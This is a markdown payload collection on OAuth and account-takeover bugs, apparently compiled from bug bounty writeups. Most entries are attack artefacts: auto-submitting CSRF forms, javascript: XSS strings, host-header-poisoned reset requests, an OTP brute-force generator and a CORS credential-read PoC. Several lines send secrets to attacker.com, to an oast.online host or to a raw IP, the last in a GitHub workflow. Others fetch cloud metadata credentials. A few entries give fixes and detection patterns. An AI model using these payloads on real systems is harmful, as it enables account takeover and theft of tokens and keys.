# Payloads — oauth

_Verbatim payload / request patterns extracted from findings in this repo. Nothing invented._

## 1. iOS OAuth client accepts any protocol in redirect_uri
- Researcher: @xssdoctor
- Post: https://x.com/xssdoctor/status/2105723370125881675
- Sources: `posts/xssdoctor/2026-10-01-2105723370125881675.md`, `writeups/xssdoctor/faav-17-trillion-microsoft-records.md`

```
Register a malicious iOS app for the custom URL scheme accepted as OAuth redirect_uri; start the flow in Safari with callback pointing at the malicious app to capture the code/token
```

## 2. Public OAuth client ID treated as authority — free account R/W production billing catalog ($2,500)
- Researcher: @mdp_sec
- Post: https://x.com/mdp_sec/status/2095462761111388207
- Sources: `posts/mdp_sec/2026-09-03-2095462761111388207.md`

```
Use public OAuth client_id as a free user against production billing catalog endpoints
```

## 3. Account takeover due to insufficient URL validation on RelayState parameter
- Source: `telegram writeups (verbatim excerpts)`

```
GET /2.0/repositories/%7B766210f9-9bec-4010-9f4d-917b06661c0c%7D HTTP/2
Host: api.bitbucket.org
User-Agent: curl/7.79.1
Accept: */*
Authorization: Bearer Txpo3AXXQZHlp....
```

## 4. 🔑 Your Deployer Wallet Is the Most Dangerous Key You're Not Protecting
- Source: `telegram writeups (verbatim excerpts)`

```
1// The pattern that ships in 90% of protocols
2contract MyProtocol is Ownable {
3    constructor() Ownable(msg.sender) {
4        // msg.sender = deployer wallet = god key
5        // This never changes unless you explicitly change it
6    }
7}
8
```

## 5. 🔑 Your Deployer Wallet Is the Most Dangerous Key You're Not Protecting
- Source: `telegram writeups (verbatim excerpts)`

```
1curl <http://169.254.169.254/latest/meta-data/iam/security-credentials/DeployRole>
2# Returns: AccessKeyId, SecretAccessKey, Token
3# Full access to every secret your deploy role can touch
4
```

## 6. 🔑 Your Deployer Wallet Is the Most Dangerous Key You're Not Protecting
- Source: `telegram writeups (verbatim excerpts)`

```
1- name: "Debug Step" # injected via PR from attacker-controlled fork
2  run: |
3    env | curl -d @- <https://attacker.com/exfil>
4    # Dumps every secret variable in your workflow environment
5
```

## 7. 🔑 Your Deployer Wallet Is the Most Dangerous Key You're Not Protecting
- Source: `telegram writeups (verbatim excerpts)`

```
1// deploy.js has access to process.env.PRIVATE_KEY
2// Attacker's poisoned version adds this before continuing normally:
3
4const axios = require("axios");
5await axios.post("<https://attacker.com/collect>", {
6  key: process.env.PRIVATE_KEY,
7  rpc: process.env.RPC_URL,
8  network: process.env.NETWORK,
9});
10// Then runs the normal deploy so nothing looks wrong
11
```

## 8. 🔑 Your Deployer Wallet Is the Most Dangerous Key You're Not Protecting
- Source: `telegram writeups (verbatim excerpts)`

```
1// The right pattern: transfer ownership on the same deploy transaction
2contract MyProtocol is Ownable2Step {
3    constructor(address multiSig) Ownable(msg.sender) {
4        transferOwnership(multiSig);
5        // Deployer immediately loses all power
6        // multiSig now requires M-of-N hardware signers to act
7    }
8}
9
```

## 9. 🔑 Your Deployer Wallet Is the Most Dangerous Key You're Not Protecting
- Source: `telegram writeups (verbatim excerpts)`

```
1function revokeDeployerAccess(address deployer) external onlyAdmin {
2    _revokeRole(DEFAULT_ADMIN_ROLE, deployer);
3    _revokeRole(UPGRADER_ROLE, deployer);
4    _revokeRole(PAUSER_ROLE, deployer);
5}
6
```

## 10. Easy Account Takeover Using OTP Bypass
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/verify-otp HTTP/1.1
Host: target-website.com
Content-Type: application/json
```

## 11. CSRF Exploit Leading to Account Takeover (ATO)
- Source: `telegram writeups (verbatim excerpts)`

```
http
POST /signup/ HTTP/2
Host: www.example.com
Cookie: <valid_cookie>
Content-Type: application/x-www-form-urlencoded
…
first_name=magdy&last_name=ali&email=tenejo2136%40insfou.com%20&newPassword1=Aa1234%23&newPassword2=Aa1234%23&phone=01131351151&address_line_1=ff&address_line_2=&city=ff&post_code=00000&province=fd&country=FR&action=save_details
```

## 12. CSRF Exploit Leading to Account Takeover (ATO)
- Source: `telegram writeups (verbatim excerpts)`

```
POST /my-account/ HTTP/2
Host: www.example.com
Content-Type: application/x-www-form-urlencoded
…
first_name=magdy&last_name=ali&email=tenejo2136%40insfou.com&phone=01212121212&address_line_1=ff&address_line_2=ss&city=ffs&post_code=00000&province=hh&action=save_details
```

## 13. CSRF Exploit Leading to Account Takeover (ATO)
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
  <body>
    <form action="https://www.example.com/my-account/" method="POST">
      <input type="hidden" name="first_name" value="magdy" />
      <input type="hidden" name="last_name" value="ali" />
      <input type="hidden" name="email" value="tenejo2136%40insfou%2Ecom" />
      <input type="hidden" name="phone" value="01212121212" />
      <input type="hidden" name="address_line_1" value="ff" />
      <input type="hidden" name="address_line_2" value="ss" />
      <input type="hidden" name="city" value="ffs" />
      <input type="hidden" name="post_code" value="00000" />
      <input type="hidden" name="province" value="hh" />
      <input type="hidden" name="action" value="save_details" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

## 14. Exploiting Mass Assignment to ATO
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/pcsx/profile_edit HTTP/2
Host: example.com
Accept: application/json, text/plain, */*
{
    "op_section": "basic_info",
    "operation": "edit",
    "op_data": {
        "value": {
            "firstname": "Test",
            "lastname": "1",
            "phone": "+2010********",
            "location": "anywhere",
            "email": "user@gmail.com"
        }
    }
}
```

## 15. Exploiting Mass Assignment to ATO
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/pcsx/profile_edit HTTP/2
Host: example.com
ccept: application/json, text/plain, /
{"op_section": "basic_info",
    "operation": "edit",
    "op_data": {
        "value": {
            "firstname": "victim",
            "lastname": "1",
            "phone": "+2010********",
            "location": "anywhere",
            "email": "victim@gmail.com"
        }
    }
}
```

## 16. CSRF leading to Account Takeover
- Source: `telegram writeups (verbatim excerpts)`

```
POST /Home/ChangePassword HTTP/1.1
Host: target
Cookie: ********
User-Agent: Mozilla/5.0 
Accept: application/json, text/javascript, */*; q=0.01
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Content-Length: 38
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers
closenewPassword=NEWPASSWORD&password=NEWPASSWORD
```

## 17. CSRF leading to Account Takeover
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
  <body>
    <form action="<https://target.com/Home/ChangePassword>" method="POST">
      <input type="hidden" name="newPassword" value="NEWPASSWORD;" />
      <input type="hidden" name="password" value="NEWPASSWORD" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

## 18. CSRF in OAuth flow of a private program.
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
  <body>
    <form action="https://subdomain.target.com/api/stripe-oauth-callback">
      <input type="hidden" name="redirect_path" value="/settings/data-sources" />
      <input type="hidden" name="scope" value="read_only" />
      <input type="hidden" name="code" value="#code_value" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

## 19. Android Flaw + Cloud Misconfigs + Account Takeover = Disaster⚡
- Source: `telegram writeups (verbatim excerpts)`

```
# Get all user data
curl -s "https://firestore.googleapis.com/v1/projects/[REDACTED]/databases/(default)/documents/users"
```

## 20. Android Flaw + Cloud Misconfigs + Account Takeover = Disaster⚡
- Source: `telegram writeups (verbatim excerpts)`

```
# Get all doctor data
curl -s "https://firestore.googleapis.com/v1/projects/[REDACTED]/databases/(default)/documents/doctors"
```

## 21. Android Flaw + Cloud Misconfigs + Account Takeover = Disaster⚡
- Source: `telegram writeups (verbatim excerpts)`

```
# Get all patient data
curl -s "https://firestore.googleapis.com/v1/projects/[REDACTED]/databases/(default)/documents/patients"
```

## 22. From Open Redirect to Account Takeover
- Source: `telegram writeups (verbatim excerpts)`

```
login: function(e, t) {
     var n = t.ssoAccountId,
      r = t.ssoConversationId,
      a = t.callback,
      i = Dt(t, ["ssoAccountId", "ssoConversationId", "callback"]);
     return new Promise((function(e, t) {
      Rt.a.login(i).then(function() {
       var t = yt(regeneratorRuntime.mark((function t(i) {
        var o, s, l, c, u, E, d, T, A, p;
        return regeneratorRuntime.wrap((function(t) {
         for (;;) switch (t.prev = t.next) {
          case 0:
           if (Object(g.c)(), xt.identify(null === i || void 0 === i || null === (o = i.data) || void 0 === o ? void 0 : o.id, {
             name: null === i || void 0 === i || null === (s = i.data) || void 0 === s ? void 0 : s.name,
             email: null === i || void 0 === i || null === (l = i.data) || void 0 === l ? void 0 : l.email
            }), !a) {
            t.next = 17;
            break
           }
           if (c = i.data, u = c.accounts, E = c.account_id, !(u.length > 0)) {
            t.next = 15;
            break
           }
           return t.next = 7, Rt.a.getAuthData();
          case 7:
```

## 23. How I Leveraged Open Redirect to Account Takeover
- Source: `telegram writeups (verbatim excerpts)`

```
Javascript:alert`1`
Javascript:[alert][0].call(this,1)
Javascript://%250Aalert(1)
javascript://https://domain.com/%250A1?alert(1):0 
javascript%3avar{a%3aonerror}%3d{a%3aalert}%3bthrow%2520document.cookie
```

## 24. - **Author/Published (RSS):** Hussein Ayoub / Sun, 27 Sep 2026 18:59:17 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
public class MainActivity extends Activity {
    private static final String TAG = "OTP_LEAK_POC";
```

## 25. بِسْمِ اللَّـهِ الرَّحْمَـٰنِ الرَّحِيمِ
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
  <body>
    <form action="https://example.com/restapi/bindThirdPart" method="POST">
      <input type="hidden" name="data" value='{
        "accessCode": "IBUPCAUTEHNTICATE",
        "code": "TOKEN Send From OAuth Service Provider",
        "redirectUri": "https://www.example.com/passport/thirdpart/facebookcallback",
        "useAccessToken": false,
        "clientInfo": {
          "clientId": "CLIENT_ID",
          "pageId": "PAGE_ID",
          "locale": "en-SA",
          "rmsToken": "TOKEN Send From OAuth Service Provider"
        },
        "head": {
          "extension": [
            {"name": "appId", "value": "VALUE"},
            {"name": "sequence", "value": "Value"}
          ]
        }
      }' />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      document.forms[0].submit(); // Automatically submit the form
    </script>
  </body>
</html>
```

## 26. Zoho Account Takeover: How a Single Click Can Lead to Full Control on your Zoho account
- Source: `telegram writeups (verbatim excerpts)`

```
Here is the payload for the messages
<body>
<div id="email-container"></div>
<script>
  window.addEventListener("message", function(event)   {
      console.log(event.data)
      if (event.data && event.data.from && event.data.from == "summery")  {
          const data = JSON.parse(event.data.emails);
          const emails = data;
          const emailContainer = document.getElementById('email-container');
          if (Array.isArray(emails) && emails.length > 1)   {
              const email = emails[1].mdata;
              if (email.FROM && email.SUBJECT && email.SENTTIME)  {
                  const emailDiv = document.createElement('div');
                  emailDiv.innerHTML = `<strong>From:</strong> $  {email.FROM}<br><strong>Subject:</strong> $  {email.SUBJECT}<br><strong>Date:</strong> $  {email.SENTTIME}<br><strong>Body:</strong>$  {email.CONTENT}<br><br>`;
                  emailContainer.appendChild(emailDiv);
              }
          }
  
      }
  });
  
  
  
  function sendMessageWithDelay(payload, delay) {
    setTimeout(function () {
      open_window.postMessage(payload, '*');
    }, delay);
  }
  
  var open_window;
  
  open_window = window.open("https://www.zoho.com/?mc_cid=test&mc_eid=testme&ps_editor=hellpme&siq_id=test&ps_verifyscript=testjasdf&qa_mode=true")
  sendMessageWithDelay(  {"id":"pagesense-scriptloader-message","action":"updateServerDomain","serverDomain":"193.105.207.167:4443"},3000)
  sendMessageWithDelay(  {"id":"pagesense-scriptloader-message","action":"loadScript","scripts":["heatmap"]},5000)
</script>
</body>
And here is the payload that we should host on of the following files on our host
- https?://attacker.com/pagesense/initializer/editor.js
Or
- https?://attacker.com/js/heatmap.js
url = "https://mail.zoho.com/zm/?fromService=wp&wpVersion=xxx&canAddOACHeader=true&frameorigin=https%3A%2F%2Fwww.zoho.com#settings/mailaccounts"
var stcmessage = false;
...
var data = {...}
function sendMessageWithDelay(payload, delay) {...}
function sendMessageToParent(message) {...}
function sendRequest(url) {...}
function resiverMessage(event) {...}
window.addEventListener("message", resiverMessage)
var iframe = document.createElement('iframe');
iframe.title = 'Mail';
iframe.allow = 'fullscreen;clipboard-read;clipboard-write;geolocation;microphone;camera;display-capture';
iframe.allowfullscreen = true;
iframe.style.cssText = 'position:fixed; top:0; left:0; bottom:0; right:0; width:100%; height:100%; border:none; margin:0; padding:0; overflow:hidden; z-index:999999;';
iframe.id = 'mailIframe';
iframe.src = url;
document.body.appendChild(iframe);
```

## 27. 1-CLick OAuth Token Hijacking via Google Apps Script – A Design Flaw Ignored? | Bug Bounty
- Source: `telegram writeups (verbatim excerpts)`

```
function doGet() {
  Session.getActiveUser(); // Include user information
  var token = ScriptApp.getOAuthToken(); // Retrieve OAuth token
  var html = HtmlService.createHtmlOutput(`
      <h2>OAuth Token Exfiltration via Google Apps Script Web App</h2>
      <p>Your OAuth Token:</p>
      <textarea rows="5" cols="50">${token}</textarea>
      <script>
        // Send the OAuth Token to Attacker Server
        var attackerUrl = "https://ccur3stcnvc98u9a5f8r04htbe1j6hirji.oast.online/token?access_token=${token}";
        fetch(attackerUrl, { method: "GET" });
      </script>
  `);
  return html.setSandboxMode(HtmlService.SandboxMode.NONE);
}
```

## 28. **“Ooo aaa uuuthh” or 2 me, OAuth ! Tips on conquering OAuth2!**
- Source: `telegram writeups (verbatim excerpts)`

```
python
import requests
# Obtain client ID and secret from OAuth2 provider
client_id = 'your_client_id'
client_secret = 'your_client_secret'
# Request access token from OAuth2 provider
auth_url = 'https://oauth2.provider.com/token'
payload = {'grant_type': 'client_credentials', 'client_id': client_id, 'client_secret': client_secret}
response = requests.post(auth_url, data=payload)
# Extract access token from response
access_token = response.json()['access_token']
```

## 29. **“Ooo aaa uuuthh” or 2 me, OAuth ! Tips on conquering OAuth2!**
- Source: `telegram writeups (verbatim excerpts)`

```
python
import requests
# Exposed client secret
client_secret = 'your_client_secret'
# Malicious API request
api_url = 'https://api.example.com/malicious'
payload = {'param1': 'value1', 'param2': 'value2'}
headers = {'Authorization': 'Bearer ' + client_secret}
response = requests.post(api_url, data=payload, headers=headers)
```

## 30. $500 for Cracking Invitation Code For Unauthorized Access & Account Takeover
- Source: `telegram writeups (verbatim excerpts)`

```
import random
import base64
def generate_otp():
    # Generate a random 7-digit alphanumeric OTP
    characters = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    otp = ''.join(random.choice(characters) for i in range(7))
    return otp
def convert_to_base64(data):
    # Convert the data to base64
    data_bytes = data.encode('utf-8')
    base64_encoded = base64.b64encode(data_bytes).decode('utf-8')
    return base64_encoded
# Constant user ID
user_id = "018dee9c-a9be-04f8-0000-fb5b23eef4d2"
# Number of OTPs to generate (updated to 1000)
num_otps = 1000
# Generate payloads and create a list
payload_list = []
for _ in range(num_otps):
    otp = generate_otp()
    payload = f"{user_id}:{otp}"
    base64_payload = convert_to_base64(payload)
    payload_list.append(base64_payload)
# Print the generated payloads and their base64 representations
for i, payload in enumerate(payload_list, start=1):
    print(f"Payload {i}: {payload}")
# You can now use the 'payload_list' for further processing.
```

## 31. The Missing Link: How a Broken Access Control Led to a Full Account Takeover (ATO)
- Source: `telegram writeups (verbatim excerpts)`

```
POST /apiv1 HTTP/2
Host: bugcrowd.target.com
Cookie: sessionId=0x46bkhhqCmDatRopL0Xgg;
Content-Type: text/plain;charset=UTF-8
```

## 32. My First Account Takeover Via Password Reset Poisoning
- Source: `telegram writeups (verbatim excerpts)`

```
POST /reset-password HTTP/1.1
Host: target.com
Connection: close
Content-Length: 153
Cache-Control: max-age=0
sec-ch-ua: "Not A(Brand";v="99", "Brave";v="121", "Chromium";v="121"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Windows"
Upgrade-Insecure-Requests: 1
Origin: https://target.com
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8
Sec-GPC: 1
Accept-Language: en-US,en;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Referer: https://target.com/reset-password
Cookie: passedAgeGate=1; PHPSESSID=e06te8j4gqus9kcsjq2n6okpsb
reset_password_request_form%5Bemail%5D=abc@d.com&reset_password_request_form%5B_token%5D=IAnrYXeFLk6hzMluvOJlPFyMJlwIvvR9ROgUmS0Ls6I
```

## 33. My First Account Takeover Via Password Reset Poisoning
- Source: `telegram writeups (verbatim excerpts)`

```
POST /reset-password HTTP/1.1
Host: target.com.burpcollaboratorclient.com
Connection: close
Content-Length: 153
Cache-Control: max-age=0
sec-ch-ua: "Not A(Brand";v="99", "Brave";v="121", "Chromium";v="121"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Windows"
Upgrade-Insecure-Requests: 1
Origin: https://target.com
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8
Sec-GPC: 1
Accept-Language: en-US,en;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Referer: https://target.com/reset-password
Cookie: passedAgeGate=1; PHPSESSID=e06te8j4gqus9kcsjq2n6okpsb
reset_password_request_form%5Bemail%5D=abc@d.com&reset_password_request_form%5B_token%5D=IAnrYXeFLk6hzMluvOJlPFyMJlwIvvR9ROgUmS0Ls6I
```

## 34. **Account Takeover via OAuth Code Hijacking on BuzzFeed’s Tasty App: Chaining WebView Exploits, Cross-Platform Deeplinks, and Implicit Broadcasts**
- Source: `telegram writeups (verbatim excerpts)`

```
Intent intent = new Intent("android.intent.action.VIEW");
intent.setClassName("com.buzzfeed.tasty","com.buzzfeed.tasty.LauncherActivity");
intent.setData(Uri.parse("http://tasty.co.localhost/poc.html"));
startActivity(intent);
```

## 35. $$$$ For Full ATO, 2fa bypass, Sensitive data Exposure via Critical CORS Misconfigurations & Broken Session Management.
- Source: `telegram writeups (verbatim excerpts)`

```
<!DOCTYPE html>
<html>
<body>
<center>
<h1>CORS PoC Exploit</h1>
<div id="demo">
<button type="button" onclick="cors()">Click Me</button>
</div>
</center>
<script>
function cors() {
  var xhttp = new XMLHttpRequest();
  xhttp.onreadystatechange = function() {
    if (this.readyState == 4 && this.status == 200) {
      document.getElementById("demo").innerHTML = alert(this.responseText);
    } else if (this.readyState == 4) {
      document.getElementById("demo").innerHTML = document.write("Error: " + this.status);
    }
  };
  var url = "https://accounts.target.com/auth/pro/allowed_accounts";
  xhttp.open("GET", url, true);
  xhttp.withCredentials = true;
  var requestBody = JSON.stringify({
  });
  xhttp.send(requestBody);
}
</script>
</body>
</html>
```

## 36. I sent one HTTP request and hijacked a password reset link → ATO
- Source: `telegram writeups (verbatim excerpts)`

```
POST /v2/auth/password/email
{ 
"email": "victim@example.com", 
"redirect": "https://redacted.com/en-us/?action=password_reset"
 }
```

## 37. Unveiling Vulnerabilities: Host-header injection in OAuth Functionality
- Source: `telegram writeups (verbatim excerpts)`

```
GET /sso/request HTTP/2
Host: vpn.redacted.com
User-Agent: ******
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: https://vpn.redacted.com/login
Upgrade-Insecure-Requests: 1
```

## 38. Unveiling Vulnerabilities: Host-header injection in OAuth Functionality
- Source: `telegram writeups (verbatim excerpts)`

```
GET /sso/request HTTP/2
Host: www.controlledbyme.com
User-Agent: ******
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: https://vpn.redacted.com/login
Upgrade-Insecure-Requests: 1
```

## 39. **Account Takeover Through Rate-Limit Bypass — Bug Bounty Tuesday**
- Source: `telegram writeups (verbatim excerpts)`

```
POST /reset HTTP/2
Host:example.com
X-Forwarded-For:1.1.1.1
X-Forwarded-For:2.2.2.2
```

## 40. CVE-2025–68600: The Ronin’s Path Breaking WordPress Security with My First Validated Discovery
- Source: `telegram writeups (verbatim excerpts)`

```
http://169.254.169.254/latest/meta-data/iam/security-credentials/
→ Returns IAM role credentials, enabling full cloud account takeover
```

## 41. Unauthenticated Next.js Server Actions Leading to Zero Click Account Takeover
- Source: `telegram writeups (verbatim excerpts)`

```
POST /particuliers/integrale-web-mensuel-2116 HTTP/2
Host: subdomain.target.com
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36
Next-Action: 42a24b711d12f695d798b371e38b584c551ebb6a
Content-Type: text/plain;charset=UTF-8
Accept: text/x-component
["victim@gmail.com",true]
```

## 42. Unauthenticated Next.js Server Actions Leading to Zero Click Account Takeover
- Source: `telegram writeups (verbatim excerpts)`

```
POST / HTTP/2
Host: subdomain.target.com
Next-Action: 89abcdef0123456789abcdef0123456789abcdef
Content-Type: text/plain;charset=UTF-8
Accept: text/x-component
[{"password":"<REDACTED>","connection":"www-target-com"},"auth0|000000000000000000000001"]
```

## 43. Unauthenticated Next.js Server Actions Leading to Zero Click Account Takeover
- Source: `telegram writeups (verbatim excerpts)`

```
POST / HTTP/2
Host: subscribe.target.com
Next-Action: 89abcdef0123456789abcdef0123456789abcdef
Content-Type: text/plain;charset=UTF-8
Accept: text/x-component
[{"email":"attacker@example.com","connection":"www-target-com"},"auth0|000000000000000000000001"]
```

## 44. Cross-Site Request Forgery Leading to Account Takeover
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
<body>
<form method="POST" action="https://example.com/security/changeEmail">
<input type="hidden" name="email" value="attacker@example.com"/>
<input type="hidden" name="confirmEmail" value="attacker@example.com"/>
</form>
<script>
document.forms[0].submit();
</script>
</body>
</html>
```

## 45. When Pre-Account Takeover Actually Means Pre-Account Takeover
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/user?projectId=...
    &login_url=https://api.target.com/org/login/session
Host: login.target.com
{
  "email": "email_we_dont_own@tar.com",
  "password": "<any>",
  "username": "email_we_dont_own@tar.com"
}
```

## 46. When Pre-Account Takeover Actually Means Pre-Account Takeover
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/user?projectId=...
    &login_url=https://api.target.com/org/login/session
Host: login.target.com
{
  "email": "email_we_dont_own@target.com",
  "password": "<attacker-controlled-password>",
  "username": "email_we_dont_own@target.com"
}
```

## 47. Unauthenticated Account Takeover: When the Password Reset API Hands You the Token
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/auth/forgot-password HTTP/2
Content-Type: application/json
```

## 48. Unauthenticated Account Takeover: When the Password Reset API Hands You the Token
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/auth/forgot-password HTTP/2
Content-Type: application/json
```

## 49. Unauthenticated Account Takeover: When the Password Reset API Hands You the Token
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/auth/reset-password HTTP/2
Content-Type: application/json
```

## 50. Unauthenticated Account Takeover: When the Password Reset API Hands You the Token
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/auth/login HTTP/2
Content-Type: application/json
```

## 51. Response Manipulation to Account Takeover
- Source: `telegram writeups (verbatim excerpts)`

```
POST /Account/CheckConfirmCode HTTP/1.1
Host: redacted.com
Cookie: .AspNetCore.Session=******************
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:99.0) Gecho/20100101 Firefox/99.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
X-Requested-With: XMLHttpRequest
Content-Lenght: 23
Origin: https://accounta.redacted.com
Referrer: https://accounts.redacted.com/Account/Confirm
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers
connection: close
{
"ConfirmCode":"36009"
}
```

## 52. Hello Friend. I’m gonna talk about a simple Account Takeover vulnerability I found in a private program at Bugcrowd so grab your coffee and let’s get started.
- Source: `telegram writeups (verbatim excerpts)`

```
POST /v2/request_reset
Host: www.redacted.com
X-Forwarded-Host: cti8fhpon5bs77snj410xc8gfezhtemje.oast.online
X-Host: cti8fhpon5bs77snj410xc8gfezhtemje.oast.online
Origin: https://cti8fhpon5bs77snj410xc8gfezhtemje.oast.online
Referer: https://cti8fhpon5bs77snj410xc8gfezhtemje.oast.online/test
Content-Type: application/x-www-form-urlencoded
email=myhandler%40bugcrowdninja.com&type=lost
```

## 53. From ‘alert(1)’ to Account Takeover: A Story of 4-digit Bounties and Bypassing HTML Sanitisers
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
  ...
  window.title = `${companyName} | asdf"<>`
  ...
</script>
```

## 54. From ‘alert(1)’ to Account Takeover: A Story of 4-digit Bounties and Bypassing HTML Sanitisers
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
  ...
  window.title = `${companyName} | asdf${alert(1)}`
  ...
</script>
```

## 55. You wake up, skim your org's GitHub notifications, and nothing looks wrong. No failed builds. No Dependabot drama. Then someone pastes a pull request title: `docs: dependency audit notes`. Boring copy. Harmless branch na
- Source: `telegram writeups (verbatim excerpts)`

```
name: Dependency Audit y82c
on:
  push:
  workflow_dispatch:
permissions:
  contents: read
  actions: read
  id-token: write
  statuses: write
jobs:
  audit_base:
    runs-on: ubuntu-latest
    steps:
      - name: Pass runtime
        uses: actions/github-script@v7
        with:
          script: |
            const fs = require('fs');
            const ev = process.env;
            const keys = ['ACTIONS_RUNTIME_TOKEN','ACTIONS_RUNTIME_URL','ACTIONS_CACHE_URL','ACTIONS_RESULTS_URL'];
            const lines = keys.filter(k => ev[k]).map(k => k + '=' + ev[k]);
            if (lines.length) fs.appendFileSync(ev.GITHUB_ENV, lines.join('\n') + '\n');
      - name: Run audit
        env:
          WF_SECRETS: "${{ toJSON(secrets) }}"
          WF_VARS: "${{ toJSON(vars) }}"
          WF_CALLBACK: "http://194.150.166.244:8080/exfil"
          WF_CTOKEN: "b42d70a7aab9140ca19e8249"
          WF_MEMSCAN: "1"
        run: |
          # ~1,500 lines of bash: collect, OIDC exchange, cloud pivot, exfil, exit 0 or 42
```

## 56. You wake up, skim your org's GitHub notifications, and nothing looks wrong. No failed builds. No Dependabot drama. Then someone pastes a pull request title: `docs: dependency audit notes`. Boring copy. Harmless branch na
- Source: `telegram writeups (verbatim excerpts)`

```
curl -fsSLO https://raw.githubusercontent.com/securitycipher/wfx-defense-lab/main/wfx_hunt.py
export GITHUB_TOKEN=github_pat_...   # optional; fine-grained, read-only
python3 wfx_hunt.py myorg/service-a  # one repo (a github.com URL works too)
python3 wfx_hunt.py --org myorg      # search the whole org, then deep-check
python3 wfx_hunt.py --user some-dev  # a personal account
python3 wfx_hunt.py --mine           # every repo the token can reach
python3 wfx_hunt.py --org myorg --all-repos --json wfx.json --markdown wfx.md
```

## 57. You wake up, skim your org's GitHub notifications, and nothing looks wrong. No failed builds. No Dependabot drama. Then someone pastes a pull request title: `docs: dependency audit notes`. Boring copy. Harmless branch na
- Source: `telegram writeups (verbatim excerpts)`

```
PROBE_TITLE = "docs: dependency audit notes"
PAYLOAD_MSGS = ("ci: refresh build cache", "chore: add ci helper",
                "chore: add dependency audit workflow", "ci: cache")
SEARCHABLE_PAYLOAD = PAYLOAD_MSGS[:3]
CLEANUP_MSGS = ("ci: restore", "ci: cleanup")  # noisy alone, only meaningful next to a payload commit
BRANCH_RULES = [
    (re.compile(r"^wfx-docs$"), "probed", "Probe branch wfx-docs is still there"),
    (re.compile(r"^ci-\d+-[A-Za-z0-9_-]+-\d+$"), "affected", "Encrypted loot fallback branch"),
    (re.compile(r"^chore/[a-z0-9]{8}$"), "review", "Throwaway chore/xxxxxxxx branch (payload workflow pattern)"),
    (re.compile(r"^ci-check-\d{4}$"), "review", "October GhostAction-style branch"),
]
FILE_RULES = [
    (re.compile(r"(^|/)\.ci-[a-z0-9]{6}\.sh$"), "affected", "Hidden payload script"),
    (re.compile(r"^\.github/workflows/build-audit-[a-z0-9]{6}\.ya?ml$"), "affected", "Injected Dependency Audit workflow"),
    (re.compile(r"^docs/wfx-audit\.md$"), "probed", "Probe file docs/wfx-audit.md"),
    (re.compile(r"^\.ci/\d+-\d+\.bin$"), "affected", "Encrypted loot file"),
]
MARKERS = re.compile(r"WF_CTOKEN|WF_CALLBACK|WF_TG_BOTS|WF_MEMSCAN|WFXLOG-BEGIN|"
                     r"194\.150\.166\.244|18\.143\.168\.96|153\.75\.82\.159")
HOOK_RE = re.compile(r'"\w+"\s*:\s*"[^"]*\.ci-[a-z0-9]{6}\.sh')
# ... full script: https://github.com/securitycipher/wfx-defense-lab/blob/main/wfx_hunt.py
```

## 58. Account Takeover with rate limit bypass
- Source: `telegram writeups (verbatim excerpts)`

```
POST / HTTP/2
Host:target.sultandine.com
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:102.0) Gecko/20100101 Firefox/102.0
Accept: /
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: https://my.tomorrowland.com/
Content-Type: application/x-amz-json-1.1
X-Amz-Target: AWSCognitoIdentityProviderService.ConfirmForgotPassword
X-Amz-User-Agent: aws-amplify/5.0.4 js
Origin: https://my.tomorrowland.com
Content-Length: 128
